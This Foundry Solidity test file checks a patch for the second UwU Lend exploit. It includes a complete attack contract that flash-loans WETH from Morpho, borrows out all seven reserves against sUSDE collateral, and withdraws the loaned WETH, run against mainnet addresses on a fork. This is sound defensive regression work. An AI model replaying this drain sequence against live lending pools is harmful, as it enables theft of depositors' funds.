// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the second UwU Lend exploit (June 2024).
//
// The fix (patch/fix.diff): LendingPool refuses to let a user with debt remove collateral
// that has a non-zero LTV (withdraw, aToken transfer, disabling it as collateral) while the
// user also holds collateral with LTV 0 but a non-zero liquidation threshold. That is Aave
// v3's validateHFAndLtv rule. sUSDE (LTV 0, liquidation threshold 80%, priced at a
// hardcoded $1.04) then cannot replace the flash-loaned WETH that opened the borrows.
//
// The patched runtime in patch/runtime/<address>.hex is the patched LendingPool source
// compiled with the on-chain implementation's exact settings and linked libraries; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode. It is etched over the implementation behind the
// LendingPool proxy.
//
// Run: _shared/run_poc.sh 2024-06-UwuLend_Second_exp --match-path test/UwuLend_Second_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IUwuLendingPool {
    function deposit(address asset, uint256 amount, address onBehalfOf, uint16 referralCode) external;
    function withdraw(address asset, uint256 amount, address to) external returns (uint256);
    function borrow(address asset, uint256 amount, uint256 interestRateMode, uint16 referralCode, address onBehalfOf)
        external;
    function repay(address asset, uint256 amount, uint256 rateMode, address onBehalfOf) external returns (uint256);
    function setUserUseReserveAsCollateral(address asset, bool useAsCollateral) external;
    function getUserAccountData(address user)
        external
        view
        returns (uint256, uint256, uint256, uint256, uint256, uint256);
}

interface IMorphoBlueFlashLoan {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

IERC20Min constant WETH = IERC20Min(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IERC20Min constant uSUSDE = IERC20Min(0xf1293141fC6ab23b2a0143Acc196e3429e0B67A6);
IERC20Min constant uWETH = IERC20Min(0x67fadbD9Bf8899d7C578db22D7af5e2E500E13e5);
IERC20Min constant DAI = IERC20Min(0x6B175474E89094C44Da98b954EedeAC495271d0F);
IERC20Min constant USDT = IERC20Min(0xdAC17F958D2ee523a2206206994597C13D831ec7);
IERC20Min constant crvUSD = IERC20Min(0xf939E0A03FB07F59A73314E73794Be0E57ac1b4E);
IERC20Min constant CRV = IERC20Min(0xD533a949740bb3306d119CC777fa900bA034cd52);
IERC20Min constant LUSD = IERC20Min(0x5f98805A4E8be255a32880FDeC7F6728C6568bA0);
IERC20Min constant FRAX = IERC20Min(0x853d955aCEf822Db058eb8505911ED77F175b99e);
IERC20Min constant uCRV = IERC20Min(0xdb1A8f07f6964EFcFfF1Aa8025b8ce192Ba59Eba);
IERC20Min constant ucrvUSD = IERC20Min(0xeb61e567cbAeAccb6C259deF92900bc59d8a14cC);
IERC20Min constant uDAI = IERC20Min(0xb95BD0793bCC5524AF358ffaae3e38c3903C7626);
IERC20Min constant uUSDT = IERC20Min(0x24959F75d7BDA1884f1Ec9861f644821Ce233c7D);
IERC20Min constant uFRAX = IERC20Min(0x8C240C385305aeb2d5CeB60425AABcb3488fa93d);
IERC20Min constant uLUSD = IERC20Min(0xaDFa5Fa0c51d11B54C8a0B6a15F47987BD500086);

IUwuLendingPool constant POOL = IUwuLendingPool(0x2409aF0251DCB89EE3Dee572629291f9B087c668);
address constant POOL_IMPL = 0x05bfA9157E92690b179033cA2f6dd1e86B25Ea4D;
IMorphoBlueFlashLoan constant MORPHO = IMorphoBlueFlashLoan(0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb);

/// The attack from test/UwuLend_Second_exp.sol (same calls, same order), moved into its own
/// contract so it can run against both versions of the LendingPool.
contract UwuLendSecondDrain {
    function run() external {
        MORPHO.flashLoan(address(WETH), WETH.balanceOf(address(MORPHO)), new bytes(0));
    }

    function onMorphoFlashLoan(uint256 amounts, bytes calldata) external {
        WETH.approve(address(msg.sender), type(uint256).max);
        WETH.approve(address(POOL), type(uint256).max);

        POOL.deposit(address(WETH), amounts, address(this), 0);

        POOL.borrow(address(WETH), WETH.balanceOf(address(uWETH)) - amounts, 2, 0, address(this));
        POOL.borrow(address(CRV), CRV.balanceOf(address(uCRV)), 2, 0, address(this));
        POOL.borrow(address(crvUSD), crvUSD.balanceOf(address(ucrvUSD)), 2, 0, address(this));
        POOL.borrow(address(DAI), DAI.balanceOf(address(uDAI)), 2, 0, address(this));
        POOL.borrow(address(USDT), USDT.balanceOf(address(uUSDT)), 2, 0, address(this));
        POOL.borrow(address(FRAX), FRAX.balanceOf(address(uFRAX)), 2, 0, address(this));
        POOL.borrow(address(LUSD), LUSD.balanceOf(address(uLUSD)), 2, 0, address(this));

        POOL.withdraw(address(WETH), type(uint256).max, address(this));
    }
}

contract UwuLendSecondPatchTest is Test {
    // The account the original PoC pranks to hand over 60M uSUSDE (pre-positioned collateral).
    address constant SUSDE_HOLDER = 0x4CD6FebA837b6944BE0b2311B7A21036e86C3354;
    string constant PATCHED_RUNTIME = "patch/runtime/0x05bfa9157e92690b179033ca2f6dd1e86b25ea4d.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 20_081_503);
        vm.label(address(POOL), "uwuLendPool");
        vm.label(POOL_IMPL, "LendingPoolImpl");
        vm.label(address(MORPHO), "MorphoBlue");
    }

    function _applyPatch() internal {
        vm.etch(POOL_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _seededAttacker() internal returns (UwuLendSecondDrain attacker) {
        attacker = new UwuLendSecondDrain{salt: bytes32(uint256(0x5ec0d))}();
        vm.prank(SUSDE_HOLDER);
        uSUSDE.transfer(address(attacker), 60_000_000 ether);
    }

    function _reserves() internal view returns (uint256[7] memory r) {
        r = [
            WETH.balanceOf(address(uWETH)),
            CRV.balanceOf(address(uCRV)),
            crvUSD.balanceOf(address(ucrvUSD)),
            DAI.balanceOf(address(uDAI)),
            USDT.balanceOf(address(uUSDT)),
            FRAX.balanceOf(address(uFRAX)),
            LUSD.balanceOf(address(uLUSD))
        ];
    }

    /// Control: the original LendingPool lets the attacker drain all seven reserves.
    function test_vulnerable_exploitDrainsReserves() public {
        UwuLendSecondDrain attacker = _seededAttacker();
        uint256 daiBefore = DAI.balanceOf(address(uDAI));
        attacker.run();
        (, uint256 debt,,,, uint256 hf) = POOL.getUserAccountData(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WETH", WETH.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker DAI", DAI.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker USDT", USDT.balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("vulnerable: debt left behind (USD)", debt, 8);
        emit log_named_decimal_uint("vulnerable: health factor", hf, 18);
        assertGt(WETH.balanceOf(address(attacker)), 350 ether, "attacker keeps the borrowed WETH");
        assertEq(DAI.balanceOf(address(attacker)), daiBefore, "attacker takes all of uDAI's DAI");
        assertEq(uWETH.balanceOf(address(attacker)), 0, "flash-loaned WETH collateral is gone");
    }

    /// The same attack against the patched LendingPool reverts and drains nothing.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        UwuLendSecondDrain attacker = _seededAttacker();
        uint256[7] memory before = _reserves();

        vm.expectRevert(bytes("6")); // Errors.VL_TRANSFER_NOT_ALLOWED
        attacker.run();

        uint256[7] memory afterR = _reserves();
        for (uint256 i = 0; i < 7; i++) {
            assertEq(afterR[i], before[i], "reserve liquidity unchanged");
        }
        assertEq(WETH.balanceOf(address(attacker)), 0, "attacker got no WETH");
        assertEq(DAI.balanceOf(address(attacker)), 0, "attacker got no DAI");
        (, uint256 debt,,,,) = POOL.getUserAccountData(address(attacker));
        assertEq(debt, 0, "no debt was left behind");
        emit log_named_decimal_uint("patched: uDAI DAI liquidity kept", afterR[3], 18);
        emit log_named_decimal_uint("patched: uWETH WETH liquidity kept", afterR[0], 18);
    }

    /// The other ways to take the WETH collateral back out are closed too.
    function test_patched_transferAndDisableCollateralBlocked() public {
        _applyPatch();
        UwuLendSecondDrain attacker = _seededAttacker();
        deal(address(WETH), address(attacker), 1_000 ether);
        vm.startPrank(address(attacker));
        WETH.approve(address(POOL), type(uint256).max);
        POOL.deposit(address(WETH), 1_000 ether, address(attacker), 0);
        POOL.borrow(address(DAI), 100_000 ether, 2, 0, address(attacker));

        vm.expectRevert(bytes("6"));
        POOL.withdraw(address(WETH), 1 ether, address(attacker));
        vm.expectRevert(bytes("6"));
        POOL.setUserUseReserveAsCollateral(address(WETH), false);
        vm.expectRevert(bytes("6"));
        uWETH.transfer(makeAddr("accomplice"), 1_000 ether);

        // Once the debt is repaid the WETH is free again.
        DAI.approve(address(POOL), type(uint256).max);
        deal(address(DAI), address(attacker), 200_000 ether);
        POOL.repay(address(DAI), type(uint256).max, 2, address(attacker));
        uint256 got = POOL.withdraw(address(WETH), type(uint256).max, address(attacker));
        vm.stopPrank();
        assertEq(got, 1_000 ether, "WETH withdrawable after repaying");
    }

    /// Honest flow through the patched functions: deposit, borrow, partial withdraw, repay, exit.
    function test_patched_depositBorrowWithdrawStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(address(WETH), alice, 10 ether);
        vm.startPrank(alice);
        WETH.approve(address(POOL), type(uint256).max);
        POOL.deposit(address(WETH), 10 ether, alice, 0);
        POOL.borrow(address(DAI), 5_000 ether, 2, 0, alice);
        assertEq(DAI.balanceOf(alice), 5_000 ether, "borrowed DAI received");

        // A user without zero-LTV collateral can still withdraw while in debt (health factor permitting).
        POOL.withdraw(address(WETH), 2 ether, alice);
        assertEq(WETH.balanceOf(alice), 2 ether, "partial withdraw with open debt");

        // Moving uWETH while in debt also still works.
        uWETH.transfer(makeAddr("bob"), 1 ether);

        deal(address(DAI), alice, 6_000 ether);
        DAI.approve(address(POOL), type(uint256).max);
        POOL.repay(address(DAI), type(uint256).max, 2, alice);
        uint256 got = POOL.withdraw(address(WETH), type(uint256).max, alice);
        vm.stopPrank();
        assertGe(got, 7 ether, "full exit after repaying");
        (, uint256 debt,,,,) = POOL.getUserAccountData(alice);
        assertEq(debt, 0);
    }
}
